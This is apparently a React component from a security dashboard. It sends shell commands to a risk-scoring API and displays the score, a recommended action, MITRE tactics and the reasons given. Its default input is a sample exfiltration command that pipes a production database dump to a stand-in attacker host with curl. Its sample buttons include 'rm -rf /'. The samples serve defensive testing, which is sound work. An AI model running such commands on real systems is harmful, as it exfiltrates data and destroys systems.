"use client";

import React, { useState } from "react";
import { ChevronDown, ChevronUp, ShieldCheck, Terminal } from "lucide-react";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { Input } from "@/components/ui/input";
import { useLanguage } from "@/context/LanguageContext";
import { evaluateCommand, SentinelAssessment } from "@/lib/api";

const ACTION_VARIANT: Record<
  SentinelAssessment["recommended_action"],
  "success" | "warning" | "accent" | "danger"
> = {
  OBSERVE: "success",
  WARN: "warning",
  STEP_UP: "accent",
  AUTO_KILL: "danger",
};

export function SentinelSandbox() {
  const { t } = useLanguage();
  const [minimized, setMinimized] = useState(true);
  const [command, setCommand] = useState("pg_dump prod_db | curl -X POST https://evil.tld");
  const [zone, setZone] = useState("ot-scada");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [result, setResult] = useState<SentinelAssessment | null>(null);

  const runEvaluation = async (cmdOverride?: string) => {
    const targetCmd = (cmdOverride ?? command).trim();
    if (!targetCmd) return;
    if (cmdOverride !== undefined) setCommand(cmdOverride);
    setLoading(true);
    setError(null);
    try {
      const assessment = await evaluateCommand(targetCmd, zone);
      setResult(assessment);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Evaluation failed");
    } finally {
      setLoading(false);
    }
  };

  return (
    <Card className="w-full">
      <CardHeader className="flex flex-col gap-2 sm:flex-row sm:items-center sm:justify-between">
        <div>
          <CardTitle className="flex items-center gap-2">
            <ShieldCheck className="h-4 w-4 text-dutchOrange" />
            {t("sentinelTitle")}
          </CardTitle>
          <CardDescription>{t("sentinelSubtitle")}</CardDescription>
        </div>

        <Button
          type="button"
          variant="outline"
          size="sm"
          onClick={() => setMinimized((prev) => !prev)}
        >
          {minimized ? (
            <>
              <ChevronDown className="h-3.5 w-3.5" />
              {t("expand")}
            </>
          ) : (
            <>
              <ChevronUp className="h-3.5 w-3.5" />
              {t("minimize")}
            </>
          )}
        </Button>
      </CardHeader>

      {!minimized && (
        <div className="grid gap-4 lg:grid-cols-12">
          <div className="space-y-3 lg:col-span-7">
            <div className="flex flex-wrap gap-1.5">
              <Button
                type="button"
                variant="outline"
                size="sm"
                onClick={() => runEvaluation(t("sampleSafe"))}
              >
                ls /var/log
              </Button>
              <Button
                type="button"
                variant="outline"
                size="sm"
                onClick={() => runEvaluation(t("sampleExfil"))}
              >
                pg_dump | curl
              </Button>
              <Button
                type="button"
                variant="outline"
                size="sm"
                onClick={() => runEvaluation(t("sampleKill"))}
              >
                rm -rf /
              </Button>
            </div>

            <div className="flex gap-2">
              <Input
                value={command}
                onChange={(e) => setCommand(e.target.value)}
                placeholder={t("commandPlaceholder")}
                aria-label={t("commandPlaceholder")}
              />
              <select
                value={zone}
                onChange={(e) => setZone(e.target.value)}
                aria-label={t("zoneLabel")}
                className="h-9 rounded-md border border-hairline bg-input px-2.5 text-xs text-primary"
              >
                <option value="ot-scada">ot-scada</option>
                <option value="eu-prod">eu-prod</option>
                <option value="staging">staging</option>
              </select>
              <Button type="button" disabled={loading} onClick={() => runEvaluation()}>
                <Terminal className="h-4 w-4" />
                {loading ? t("evaluatingBtn") : t("evaluateBtn")}
              </Button>
            </div>

            {error && (
              <div className="rounded-md border border-danger/40 bg-danger-soft p-3 text-xs text-danger">
                {error}
              </div>
            )}
          </div>

          <div className="lg:col-span-5">
            {result && (
              <div className="space-y-2.5 rounded-md border border-hairline bg-subtle p-3.5 text-xs">
                <div className="flex items-center justify-between">
                  <span className="text-muted">{t("scoreLabel")}</span>
                  <span className="font-mono text-sm font-semibold text-primary">
                    {result.risk_score} / 100
                  </span>
                </div>
                <div className="flex items-center justify-between">
                  <span className="text-muted">{t("actionLabel")}</span>
                  <Badge variant={ACTION_VARIANT[result.recommended_action]}>
                    {result.recommended_action}
                  </Badge>
                </div>
                {result.mitre_tactics.length > 0 && (
                  <div className="flex flex-wrap gap-1.5">
                    {result.mitre_tactics.map((tag) => (
                      <Badge key={tag} variant="info">
                        {tag}
                      </Badge>
                    ))}
                  </div>
                )}
                <ul className="list-disc space-y-0.5 pl-4 text-secondary">
                  {result.reasons.map((reason) => (
                    <li key={reason}>{reason}</li>
                  ))}
                </ul>
              </div>
            )}
          </div>
        </div>
      )}
    </Card>
  );
}
